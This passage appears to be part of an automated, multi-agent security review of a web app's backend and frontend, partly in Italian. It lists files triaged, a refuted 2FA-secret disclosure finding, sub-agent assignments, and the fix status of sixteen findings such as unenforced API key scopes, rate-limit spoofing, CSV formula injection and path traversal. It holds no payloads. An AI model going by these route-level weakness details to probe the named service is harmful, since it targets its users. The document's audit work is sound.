| `backend/app.js` | flagged logic: config sessione cookie (domain .tnl.one), CORS allowlist *.tnl.one con credentials, CSRF origin check |
| `backend/src/routes/auth.js` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `backend/src/database/dao/UserDao.js` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `backend/src/routes/users.js` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `components/LoginPage.jsx` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `components/ResetPasswordPage.jsx` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `backend/src/database/migrations/20261217000000-add-email-verification-to-users.js` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `stores/AuthStore.js` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `backend/src/database/models/User.js` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `components/RegisterPage.jsx` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `backend/src/database/migrations/20240722000000-add-reset-password-fields-to-users.js` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `backend/src/database/migrations/20261219000000-add-2fa-to-users.js` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `components/ForgotPasswordPage.jsx` | logic-heavy by its path (authentication, sessions, tokens, payments or state) |
| `components/ApiCodeSnippets.jsx` | 52 lines mention inputs, routing or dangerous operations |
| `components/DocsPage.jsx` | 42 lines mention inputs, routing or dangerous operations |
| `backend/scripts/test-chatgpt.cjs` | 32 lines mention inputs, routing or dangerous operations |
| `backend/src/routes/index.js` | 29 lines mention inputs, routing or dangerous operations |
| `backend/src/database/migrations/20240101000000-initial-schema-setup.js` | 28 lines mention inputs, routing or dangerous operations |
| `ApiClient.js` | 26 lines mention inputs, routing or dangerous operations |
| `components/ApiTryOutView.jsx` | 20 lines mention inputs, routing or dangerous operations |
| `App.jsx` | 18 lines mention inputs, routing or dangerous operations |
| `components/LegalPage.jsx` | 18 lines mention inputs, routing or dangerous operations |
| `components/ProfilePage.jsx` | 18 lines mention inputs, routing or dangerous operations |
| `backend/scripts/gen-openapi.js` | 16 lines mention inputs, routing or dangerous operations |
| `components/CommentSection.jsx` | 16 lines mention inputs, routing or dangerous operations |
| `components/HomePage.jsx` | 16 lines mention inputs, routing or dangerous operations |
| `public/sw.js` | 15 lines mention inputs, routing or dangerous operations |
| `sw.js` | 15 lines mention inputs, routing or dangerous operations |
| `backend/src/database/migrations/20261216000000-add-community-and-referral-fields.js` | 13 lines mention inputs, routing or dangerous operations |
| `backend/swaggerConfig.js` | 13 lines mention inputs, routing or dangerous operations |
| `backend/src/routes/ai.js` | 12 lines mention inputs, routing or dangerous operations |
| `stores/ProjectStore.js` | 12 lines mention inputs, routing or dangerous operations |
| `components/ApiKeysManagerDialog.jsx` | 10 lines mention inputs, routing or dangerous operations |
| `scripts/gen-client.mjs` | 10 lines mention inputs, routing or dangerous operations |
| `components/ApiSpecModal.jsx` | 9 lines mention inputs, routing or dangerous operations |
| `vite.config.js` | 9 lines mention inputs, routing or dangerous operations |
| `backend/scripts/link-support-ticket.js` | 7 lines mention inputs, routing or dangerous operations |
| `backend/src/database/config/config.js` | 7 lines mention inputs, routing or dangerous operations |
| `backend/src/database/seeders/20240101000001-initial-seed-data.js` | 7 lines mention inputs, routing or dangerous operations |
| `backend/src/database/migrations/20261216150000-add-contributorId-to-branches.js` | 6 lines mention inputs, routing or dangerous operations |
| `backend/src/database/migrations/20261218000000-create-support-tickets.js` | 6 lines mention inputs, routing or dangerous operations |
| `components/TeamManager.jsx` | 6 lines mention inputs, routing or dangerous operations |
| `agentPrompt.js` | 5 lines mention inputs, routing or dangerous operations |
| `components/ProjectsDashboard.jsx` | 5 lines mention inputs, routing or dangerous operations |
| `components/PublicHeader.jsx` | 5 lines mention inputs, routing or dangerous operations |
| `components/ReviewView.jsx` | 5 lines mention inputs, routing or dangerous operations |
| `stores/UIStore.js` | 5 lines mention inputs, routing or dangerous operations |
| `vscode-extension/extension.js` | 5 lines mention inputs, routing or dangerous operations |
| `backend/bin/www.js` | 4 lines mention inputs, routing or dangerous operations |
| `backend/src/database/migrations/20240723120000-add-isProtected-to-branches.js` | 4 lines mention inputs, routing or dangerous operations |
| `backend/src/database/migrations/20261216120000-add-description-to-projects.js` | 4 lines mention inputs, routing or dangerous operations |
| `backend/src/database/migrations/20261216140000-add-contribBranch-to-teammemberships.js` | 4 lines mention inputs, routing or dangerous operations |
| `backend/src/database/models/index.js` | 4 lines mention inputs, routing or dangerous operations |
| `components/CommitDetailDialog.jsx` | 4 lines mention inputs, routing or dangerous operations |
| `components/VerifyEmailPage.jsx` | 4 lines mention inputs, routing or dangerous operations |
| `backend/src/database/dao/SupportDao.js` | 3 lines mention inputs, routing or dangerous operations |
| `backend/src/helpers/mailer.js` | 3 lines mention inputs, routing or dangerous operations |
| `components/ApiExamplePanel.jsx` | 3 lines mention inputs, routing or dangerous operations |
| `components/ContributePage.jsx` | 3 lines mention inputs, routing or dangerous operations |
| `components/Header.jsx` | 3 lines mention inputs, routing or dangerous operations |
| `components/HistoryView.jsx` | 3 lines mention inputs, routing or dangerous operations |
| `components/TermList.jsx` | 3 lines mention inputs, routing or dangerous operations |
| `components/TwoFactorDialog.jsx` | 3 lines mention inputs, routing or dangerous operations |
| `stores/RootStore.js` | 3 lines mention inputs, routing or dangerous operations |
| `backend/src/database/Sequelize.js` | 2 lines mention inputs, routing or dangerous operations |
| `components/AiActionsDialog.jsx` | 2 lines mention inputs, routing or dangerous operations |
| `components/ProjectCard.jsx` | 2 lines mention inputs, routing or dangerous operations |
| `backend/src/constants.js` | 1 line mention inputs, routing or dangerous operations |
| `backend/src/database/models/ApiKey.js` | 1 line mention inputs, routing or dangerous operations |
| `backend/src/database/models/Comment.js` | 1 line mention inputs, routing or dangerous operations |
| `backend/src/database/models/Commit.js` | 1 line mention inputs, routing or dangerous operations |
| `components/SupportPage.jsx` | 1 line mention inputs, routing or dangerous operations |
| `components/ThemeSelector.jsx` | 1 line mention inputs, routing or dangerous operations |

### Quick-pass findings the depth review dropped

- `backend/src/database/dao/ProjectDao.js:845` medium Secret 2FA disclosure via GET /api/v1/auth/me con API key (CWE-200): Path refuted. validateAndGetApiKey (ProjectDao.js:844-848) does leave twoFactorSecret/recoveryCodes/emailVerificationToken in the returned creator object, but no route returns that raw object: GET /api/v1/auth/me (routes/auth.js:118-124) applies no API-key auth middleware, so req.user there comes only from passport.session() -> deserializeUser (config/passport.js:60-67) -> UserDao.getUserById -> parseUser (UserDao.js:60-69), which deletes twoFactorSecret, recoveryCodes and emailVerificationToken/Expires; API-key requests to /me get 401. The only res.json(req.user) in the codebase is that same /me handler; MCP tools use req.user.id only (mcp.js:114,197,224,390), users.js:75 returns only a boolean, support.js:88 uses name/email/id, and public.js:55 passes user to contributeToProject which reads only user.id and contribBranchName(user) (constants.js:112-116).


## Sub-agents

Each sub-agent reviewed its list in rounds, woken by the server's dispatcher; a file taken over from another sub-agent says which, and why.

| Sub-agent | Files (status, findings) |
| --- | --- |
| sunfire-1 | `backend/src/routes/projects.js` (done, 2)<br>`backend/src/routes/index.js` (done, 0)<br>`backend/src/routes/mcp.js` (done, 3)<br>`backend/src/routes/oauth.js` (done, 0)<br>`components/Header.jsx` (done, 0, from sunfire-21: not started)<br>`components/TermList.jsx` (done, 0, from sunfire-21: not started)<br>`components/AiActionsDialog.jsx` (done, 0, from sunfire-21: not started) |
| sunfire-2 | `backend/src/middleware/auth.js` (done, 2)<br>`backend/src/database/dao/ProjectDao.js` (done, 2)<br>`backend/src/database/dao/UserDao.js` (done, 0)<br>`backend/src/database/ensureSelfProject.js` (done, 1) |
| sunfire-3 | none left |
| sunfire-4 | `backend/src/config/WebSocketServer.js` (done, 2)<br>`backend/src/routes/auth.js` (done, 0)<br>`backend/src/helpers/mailer.js` (done, 0)<br>`backend/bin/www.js` (done, 0)<br>`backend/src/database/migrations/20261216150000-add-contributorId-to-branches.js` (done, 0, from sunfire-17: not started)<br>`components/HistoryView.jsx` (done, 0, from sunfire-19: not started) |
| sunfire-5 | `backend/src/config/passport.js` (done, 0)<br>`backend/app.js` (done, 1)<br>`backend/swaggerConfig.js` (done, 0)<br>`backend/src/database/Sequelize.js` (done, 0)<br>`backend/src/helpers/totp.js` (done, 1, from sunfire-7: not started)<br>`backend/src/routes/users.js` (done, 0, from sunfire-7: not started)<br>`backend/src/database/migrations/20261217000000-add-email-verification-to-users.js` (done, 0, from sunfire-7: not started)<br>`public/sw.js` (done, 0, from sunfire-15: not started)<br>`sw.js` (done, 0, from sunfire-15: not started)<br>`vite.config.js` (done, 0, from sunfire-15: not started)<br>`backend/src/database/migrations/20261218000000-create-support-tickets.js` (done, 0, from sunfire-18: not started)<br>`backend/src/database/migrations/20240723120000-add-isProtected-to-branches.js` (done, 0, from sunfire-18: not started)<br>`backend/src/database/migrations/20261216120000-add-description-to-projects.js` (done, 0, from sunfire-18: not started)<br>`stores/RootStore.js` (done, 0, from sunfire-3: not started)<br>`backend/src/database/models/Comment.js` (done, 0, from sunfire-22: not started)<br>`backend/src/database/models/Commit.js` (done, 0, from sunfire-22: not started)<br>`components/SupportPage.jsx` (done, 0, from sunfire-22: not started) |
| sunfire-6 | none left |
| sunfire-7 | none left |
| sunfire-8 | none left |
| sunfire-9 | `stores/AuthStore.js` (done, 0)<br>`stores/ProjectStore.js` (done, 1)<br>`backend/src/database/models/User.js` (done, 0)<br>`backend/src/database/models/ApiKey.js` (done, 0)<br>`backend/src/database/migrations/20240722000000-add-reset-password-fields-to-users.js` (done, 0, from sunfire-10: not started)<br>`backend/src/database/migrations/20261219000000-add-2fa-to-users.js` (done, 0, from sunfire-10: not started)<br>`backend/src/database/migrations/20240101000000-initial-schema-setup.js` (done, 0, from sunfire-10: not started)<br>`backend/src/routes/ai.js` (done, 0, from sunfire-7: not started)<br>`agentPrompt.js` (done, 0, from sunfire-15: not started)<br>`backend/src/database/migrations/20261216140000-add-contribBranch-to-teammemberships.js` (done, 0, from sunfire-18: not started)<br>`components/ProjectCard.jsx` (done, 0, from sunfire-16: not started) |
| sunfire-10 | none left |
| sunfire-11 | `components/ForgotPasswordPage.jsx` (done, 0)<br>`components/ApiCodeSnippets.jsx` (done, 0)<br>`components/ApiSpecModal.jsx` (done, 0)<br>`components/ApiTryOutView.jsx` (done, 0)<br>`server.cjs` (done, 1, from sunfire-3: not started)<br>`ApiClient.js` (done, 0, from sunfire-3: not started)<br>`stores/UIStore.js` (done, 0, from sunfire-3: not started)<br>`components/ProfilePage.jsx` (done, 0, from sunfire-14: not started)<br>`components/CommentSection.jsx` (done, 0, from sunfire-14: not started)<br>`components/TwoFactorDialog.jsx` (done, 0, from sunfire-14: not started)<br>`scripts/gen-client.mjs` (done, 0, from sunfire-17: not started)<br>`backend/src/database/config/config.js` (done, 0, from sunfire-17: not started)<br>`backend/src/database/seeders/20240101000001-initial-seed-data.js` (done, 0, from sunfire-17: not started)<br>`backend/src/database/dao/SupportDao.js` (done, 0, from sunfire-6: not started)<br>`components/ThemeSelector.jsx` (done, 0, from sunfire-14: not started) |
| sunfire-12 | none left |
| sunfire-13 | `backend/scripts/test-chatgpt.cjs` (done, 0)<br>`backend/scripts/gen-openapi.js` (done, 0)<br>`backend/scripts/link-support-ticket.js` (done, 0)<br>`backend/src/database/migrations/20261216000000-add-community-and-referral-fields.js` (done, 0)<br>`components/LoginPage.jsx` (done, 0, from sunfire-8: not started)<br>`components/ResetPasswordPage.jsx` (done, 0, from sunfire-8: not started)<br>`components/RegisterPage.jsx` (done, 0, from sunfire-8: not started)<br>`components/DocsPage.jsx` (done, 0, from sunfire-12: not started)<br>`components/LegalPage.jsx` (done, 0, from sunfire-12: not started)<br>`components/HomePage.jsx` (done, 0, from sunfire-12: not started)<br>`components/PublicHeader.jsx` (done, 0, from sunfire-12: not started)<br>`backend/src/constants.js` (done, 0, from sunfire-10: not started) |
| sunfire-14 | none left |
| sunfire-15 | none left |
| sunfire-16 | none left |
| sunfire-17 | none left |
| sunfire-18 | none left |
| sunfire-19 | none left |
| sunfire-20 | `vscode-extension/extension.js` (done, 0)<br>`components/ApiExamplePanel.jsx` (done, 0)<br>`components/ContributePage.jsx` (done, 0)<br>`backend/src/routes/public.js` (done, 0, from sunfire-6: not started)<br>`backend/src/routes/support.js` (done, 0, from sunfire-6: not started)<br>`backend/src/database/models/index.js` (done, 0, from sunfire-6: not started)<br>`App.jsx` (done, 0, from sunfire-8: not started)<br>`components/ApiKeysManagerDialog.jsx` (done, 0, from sunfire-16: not started)<br>`components/TeamManager.jsx` (done, 0, from sunfire-16: not started)<br>`components/ProjectsDashboard.jsx` (done, 0, from sunfire-16: not started)<br>`components/ReviewView.jsx` (done, 0, from sunfire-19: not started)<br>`components/CommitDetailDialog.jsx` (done, 0, from sunfire-19: not started)<br>`components/VerifyEmailPage.jsx` (done, 0, from sunfire-19: not started) |
| sunfire-21 | none left |
| sunfire-22 | none left |

- Left out by the skip rules: 40 documentation, media or data file, 3 repository metadata, 2 lock file, 1 documentation or example.
- Not readable: `backend/.sequelizerc` (empty file), `backend/index.js` (empty file), `backend/src/database/seed.js` (empty file), `components/BrandIcons.jsx` (empty file).

---

## Fix status (2026-12-18, commit eb41246 su dev)

| # | Severity | Finding | Stato |
|---|---|---|---|
| 1 | HIGH | Author record completo nelle read progetto | ✅ fixato (attributes id/name/avatarInitials) — verificato su staging: 0 campi sensibili, author keys = id,name,avatarInitials |
| 2 | HIGH | addMember ritorna record utente completo | ✅ fixato (sanitizeUserRecord) |
| 3 | HIGH | API key permissions non enforceate | ✅ fixato — verificato: readonly GET 200 / PUT 403 / MCP write "read-only API key"; admin routes richiedono chiave admin |
| 4 | HIGH | Scope progetto API key non enforceato su MCP | ✅ fixato — verificato: get_project su progetto estero → "scoped to project" |
| 5-6 | HIGH | requireBranchNotProtected mancante su 2 route | ✅ fixato (entrambe le route ora protette) |
| 7 | MEDIUM | Rate limit XFF spoofing | ❌ non riproducibile: test empirico su staging con 25 XFF rotanti → 429 dopo 20 richieste (il proxy Coolify/Traefik accoda la IP reale). Finding teorico in questa topologia, nessun cambio codice |
| 8 | MEDIUM | list_projects espone tutti i progetti del creator | ✅ fixato (filtro sul projectId della chiave) |
| 9 | MEDIUM | Rate limit lasco tool MCP register | ✅ fixato (5/min/IP) — verificato: 6° register bloccato |
| 10 | MEDIUM | CSV formula injection su term key | ✅ fixato (sanitizzazione chiave come i valori) |
| 11 | LOW | Secret sessione hard-coded (dev) | ✅ fixato (random per-boot) |
| 12-13 | LOW | WebSocket typing (membership skip + userName spoof) | ✅ fixato (payload senza projectId ignorato; userName lato server) |
| 14 | LOW | Self-project name-squatting | ✅ fixato (lookup scoped all'owner di servizio) — verificato: nessun duplicato dopo riavvio staging |
| 15 | LOW | Recovery code 2FA non atomici | ✅ fixato (UPDATE condizionato) |
| 16 | LOW | Guard path traversal server.cjs | ✅ fixato (separatore nel prefix check) |

Verifiche eseguite su staging post-deploy: login OK, contribute OK, MCP initialize/tools OK, register rate limit OK, enforcement API key OK (4 test), read progetto senza campi sensibili OK.
